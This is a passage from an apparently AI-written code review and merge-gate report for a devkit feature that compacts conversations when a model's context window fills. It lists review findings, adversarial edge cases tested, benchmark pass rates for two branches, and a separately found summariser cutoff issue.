| Tool-call pairs are never split | TRUE. The devkit uses the shared `recentTailStart`, and its start is always after the leading `system` messages, so the `system` option stays at index 0. Mutation (drop `unmatched.size === 0`) → `recentTailStart` «a pair whose call no longer fits…» red. |
| Public API | Additive only: `contextWindow` ×2, `compact?: "auto"`, the `compaction` event, `ContextWindowFullError` (runtime export + `.d.ts` snapshot). The new `./internal/*` subpaths stay out of the public closure (api-report green). |

**Findings (nits, non-blocking)**
1. No devkit-level test asserts that a compacted request carries no dangling `tool` result. Pairing is pinned only by the shared `recentTailStart` unit test. Add a tail that starts inside a tool round to `devkit-compact.test.ts`.
2. `ContextWindowFullError.usage` is a mutable public field (`errors.ts`, snapshot). It is set after the fact by `run.ts`. Consider `readonly` plus an internal setter before 1.0.
3. The probe's timeout path (a hanging `/models`) has no test in the suite. It works in my trace.
4. Test 9 (min(declared, server)) runs on OpenAI only. The Anthropic min path is exercised only through the shared `windowOf`.
5. `ANTHROPIC_KNOWN_WINDOWS` values are not checked against a source in this review. A stale entry that OVERSTATES a window delays the preflight. It still converges: refusal → compaction → split → `noFit` → `ContextWindowFullError`.

**Attacks tried:** a summary refused by the server (the table overstated the window) → split → `CompactError` → `ContextWindowFullError`, holds. Final round full → swallowed as `capped`, the same as tentacle, holds. Anthropic `promptTokens` as the anchor includes cache read/creation (`anthropic.ts:433-436`), holds. A second fill → `ContextWindowFullError` with `usage`, holds (trace). The mutations above all bit.

**Unverified:** live Anthropic thinking blocks in the kept tail; the harness bench.

**Executor:** honest and precise. The drift is declared (test 3 was vacuous and was fixed, 4b was redesigned), the red-first evidence is recorded, and nothing is over-claimed.

## Execution — S3c merge gate (harness bench)

*— claude-opus-5-5 (orchestrator), 2026-12-28*

Run 28/12 on the home server's Qwen4, same mechanism and sampling as the S3 gate; A = main-4db697e0 (merge-base), B = devkit-s3c-a2e182d6; images sha-checked 22/22 per arm before and after; 0 timeouts / contended / infra.

1. **Full suite, default window** (22 tasks × 2 per arm, interleaved): A 41/44, B 39/44 (reference band 34–41) → NEUTRAL. No task crossed an automatic compaction (largest prompt 108k vs a 115k window): this run proves only «no regression when compaction does not fire».
2. **Compaction run, `contextBudget.window` forced to 32k** (the five tasks with the largest prompts — llm-inference-batching-scheduler, custom-memory-heap-crash, cobol-modernization, go-ledgerd, db-wal-recovery — × 2 per arm): pass 7/10 both. B: 4 `auto_compact` events, all succeeded. A: 0 events — 3 attempts, each ended `length` at the summariser's 4096-token cap (twice the model spent the whole cap reasoning, content empty), then «context window is full».
3. **Decision check:** the summariser requests of A and B are byte-identical apart from the summarised conversation (same system prompt, instruction, serialisation, `max_tokens` 4096, sampling; no stop / thinking fields) on all 7 attempts. Rerun of the 3 tasks where A failed (2 more reps per arm, 32k): 11/11 pass (one A rep lost to a driver interruption, not counted); one compaction per arm, both succeeded.

Combined: A 1 event (+3 cut-off attempts), B 6 events. The cut-offs are the model's output length, not S3c (identical requests; A succeeds on rerun).

**Verdict: NEUTRAL; the gate condition (each arm crosses a compaction) holds on the combined runs** → merge.

**Found, not S3c (pre-existing on main):** with a 32k window, Qwen4 often spends the summariser's whole 4096-token cap reasoning, so automatic compaction fails and the run ends «context window is full». A separate `fix/` task (retry, a higher cap or reasoning off for the summariser).
